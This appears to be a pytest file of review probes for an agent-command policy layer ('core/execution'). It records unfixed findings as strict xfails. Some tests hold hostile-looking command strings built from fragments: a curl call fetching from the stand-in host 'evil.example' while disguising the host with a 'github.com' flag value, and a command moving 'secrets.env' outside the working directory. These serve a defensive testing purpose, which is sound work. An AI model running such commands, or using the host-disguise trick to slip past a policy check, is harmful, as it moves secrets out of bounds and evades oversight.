"""Probes for the Qwen T-2240 review of core/execution (round 52, branch pv20-fyq160).

Each test states the behaviour the review expects. A strict xfail is a finding not yet fixed;
its reason is the observed failure. Attack-shaped strings are built from fragments here.
"""
from types import SimpleNamespace

import pytest

from archeus.core.execution import canonical as C
from archeus.core.execution import manager as M
from archeus.core.execution import pressure as P
from archeus.core.execution.manager import ExecutionManager
from v1.unit.test_gaps27_core_execution_manager_a import _bare


def _ctx(tmp_path):
    return {'workdir': str(tmp_path), 'cwd': str(tmp_path), 'branch': None}


@pytest.mark.xfail(strict=True, reason="F1: the legacy policy host is the first dotted word, a curl flag value")
def test_f1_curl_policy_host_is_the_url_not_a_dotted_flag_value(tmp_path):
    cmd = 'curl -o ' + 'github' + '.com https://' + 'evil.example' + '/x'
    (action,), _ = C.canonicalise('Bash', cmd, _ctx(tmp_path))
    assert action.host == 'evil.example'


@pytest.mark.xfail(strict=True, reason="F2: a held mv/cp/rm label carries no operand paths")
def test_f2_held_file_command_carries_its_operands(tmp_path):
    cmd = 'mv secrets.env ' + '..' + '/outside/'
    (action,), unclassified = C.canonicalise_hook('Bash', {'command': cmd}, _ctx(tmp_path))[0]
    assert unclassified is False
    assert action.paths and any('outside' in p for p in action.paths)


@pytest.mark.xfail(strict=True, reason="F5: an account with no ResourcePolicy row raises in _ceilings")
def test_f5_ceilings_skips_an_account_with_no_policy_row(monkeypatch):
    acct = SimpleNamespace(id='acc', harness_id='fake', home_ref=None)
    monkeypatch.setattr(M.rows, 'get', lambda r, kind, id_: SimpleNamespace(entity=acct))
    monkeypatch.setattr(M.rows, 'where', lambda r, kind, **kw: [])
    m = _bare(usage=SimpleNamespace(read=lambda a: {'windows': {'w': 99}}))
    m._stop_account = lambda *a: None
    m._ceilings([SimpleNamespace(account_id='acc', state='RUNNING')])


@pytest.mark.xfail(strict=True, reason="F6: a failed window probe is cached as 0 and never asked again")
def test_f6_unknown_window_is_asked_again_on_the_next_report(monkeypatch):
    m = _bare()
    answers = iter([(None, 'none'), (200, 'offer')])
    monkeypatch.setattr(m, '_window', lambda e, a: next(answers), raising=False)
    p = ExecutionManager._fresh(None, None, 1, 0, None)
    e = SimpleNamespace(id='x')
    key = P.INPUT_KEYS[0]
    m._pressure(e, p, {key: 100})
    assert p['pressure'] is None
    m._pressure(e, p, {key: 100})
    assert p['pressure'] == 0.5


@pytest.mark.xfail(strict=True, reason="F7: a tool input with no command or path is stored whole")
def test_f7_tool_line_without_command_or_path_names_keys_only():
    body = 'BODY_' + 'SECRET_TEXT'
    got = M.line_of({'type': 'tool', 'name': 'NotebookEdit',
                     'input': {'notebook_path': 'n.ipynb', 'new_source': body}})
    assert body not in got


@pytest.mark.xfail(strict=True, reason="F8: DECISION lines are kept for the process lifetime, not the newest 30")
def test_f8_decision_lines_keep_only_the_newest_thirty():
    p = ExecutionManager._fresh(None, None, 1, 0, None)
    text = '\n'.join('DECISION: step %d' % i for i in range(40))
    M._facts_from({'type': 'assistant', 'text': text}, p)
    assert len(p['decisions']) <= 30
    assert p['decisions'][-1].endswith('39')
